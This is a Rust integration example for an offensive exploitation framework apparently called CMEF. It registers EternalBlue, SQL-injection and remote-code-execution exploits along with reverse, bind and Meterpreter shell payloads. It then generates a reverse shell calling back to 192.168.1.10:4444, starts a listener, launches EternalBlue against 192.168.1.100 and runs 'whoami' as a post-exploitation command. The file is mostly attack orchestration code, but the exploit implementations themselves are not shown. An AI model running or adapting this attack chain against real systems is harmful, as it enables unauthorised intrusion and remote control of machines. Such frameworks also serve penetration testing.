//! Full integration example showing how to use the CMEF framework

use cmef::{PluginRegistry, Orchestrator};
use cmef::exploits::*;
use cmef::payloads::*;
use cmef::listeners::*;
use cmef::agents::*;
use serde_json::json;
use std::sync::Arc;

#[tokio::main]
async fn main() -> Result<(), Box<dyn std::error::Error>> {
    // Initialize logging
    env_logger::Builder::from_default_env()
        .format_timestamp_millis()
        .init();

    println!("╔════════════════════════════════════════════════════╗");
    println!("║     CMEF Framework Integration Example            ║");
    println!("╚════════════════════════════════════════════════════╝\n");

    // Step 1: Create and populate registry
    println!("[*] Creating plugin registry...");
    let registry = Arc::new(PluginRegistry::new());

    registry.register_exploit("exploit/eternalblue".to_string(), EternalBlueExploit::new())?;
    registry.register_exploit("exploit/sqli".to_string(), SqlInjectionExploit::new())?;
    registry.register_exploit("exploit/service_rce".to_string(), ServiceRceExploit::new())?;

    registry.register_payload("payload/reverse_shell".to_string(), ReverseShellPayload::new())?;
    registry.register_payload("payload/bind_shell".to_string(), BindShellPayload::new())?;
    registry.register_payload("payload/meterpreter".to_string(), MeterpreterPayload::new())?;

    registry.register_listener("listener/tcp_reverse".to_string(), TcpReverseListener::new())?;
    registry.register_listener("listener/http".to_string(), HttpListener::new())?;

    registry.register_agent("agent/shell".to_string(), ShellAgent::new())?;
    registry.register_agent("agent/windows_cmd".to_string(), WindowsCmdAgent::new())?;
    registry.register_agent("agent/powershell".to_string(), PowerShellAgent::new())?;

    println!("[+] Registry populated with plugins\n");

    // Step 2: Create orchestrator
    println!("[*] Creating orchestrator...");
    let orchestrator = Arc::new(Orchestrator::new(registry.clone()));
    println!("[+] Orchestrator created\n");

    // Step 3: List available plugins
    println!("[*] Available Exploits:");
    for exploit in registry.list_exploits() {
        println!("    - {} ({})", exploit.id, exploit.description);
    }
    println!();

    println!("[*] Available Payloads:");
    for payload in registry.list_payloads() {
        println!("    - {} ({})", payload.id, payload.description);
    }
    println!();

    println!("[*] Available Listeners:");
    for listener in registry.list_listeners() {
        println!("    - {} ({})", listener.id, listener.description);
    }
    println!();

    println!("[*] Available Agents:");
    for agent in registry.list_agents() {
        println!("    - {} ({})", agent.id, agent.description);
    }
    println!();

    // Step 4: Generate a payload
    println!("[*] Generating reverse shell payload...");
    let payload_config = json!({
        "lhost": "192.168.1.10",
        "lport": 4444
    });

    let payload_data = orchestrator.generate_payload("payload/reverse_shell", &payload_config).await?;
    println!("[+] Payload generated!");
    println!("    Format: {:?}", payload_data.format);
    println!("    Architecture: {}", payload_data.arch);
    println!("    OS: {}", payload_data.os);
    println!("    Size: {} bytes\n", payload_data.data.len());

    // Step 5: Start a listener
    println!("[*] Starting TCP reverse listener...");
    let listener_config = json!({
        "address": "0.0.0.0",
        "port": 4444
    });

    orchestrator.start_listener("listener/tcp_reverse", &listener_config).await?;
    println!("[+] Listener started on 0.0.0.0:4444\n");

    // Step 6: Execute an exploit
    println!("[*] Executing EternalBlue exploit...");
    let exploit_config = json!({
        "target": "192.168.1.100",
        "payload": "reverse_shell"
    });

    let (exploit_result, session) = orchestrator
        .run_exploit("exploit/eternalblue", "192.168.1.100", &exploit_config)
        .await?;

    println!("[+] Exploit execution completed!");
    println!("    Success: {}", exploit_result.success);
    println!("    Message: {}", exploit_result.message);
    if let Some(token) = exploit_result.session_token {
        println!("    Session Token: {}", token);
    }
    println!("    Session ID: {}\n", session.session_id);

    // Step 7: Execute agent commands
    println!("[*] Executing post-exploitation commands...");
    let cmd_result = orchestrator
        .execute_agent_command("agent/shell", "whoami", &session)
        .await?;
    println!("[+] Command result: {}", cmd_result);

    let info = orchestrator
        .get_agent_info("agent/shell", &session)
        .await?;
    println!("[+] Agent info:\n{}\n", serde_json::to_string_pretty(&info)?);

    // Step 8: Get framework statistics
    println!("[*] Framework Statistics:");
    let stats = orchestrator.get_stats().await?;
    println!("{}", serde_json::to_string_pretty(&stats)?);

    println!("\n[+] Example completed successfully!");

    Ok(())
}
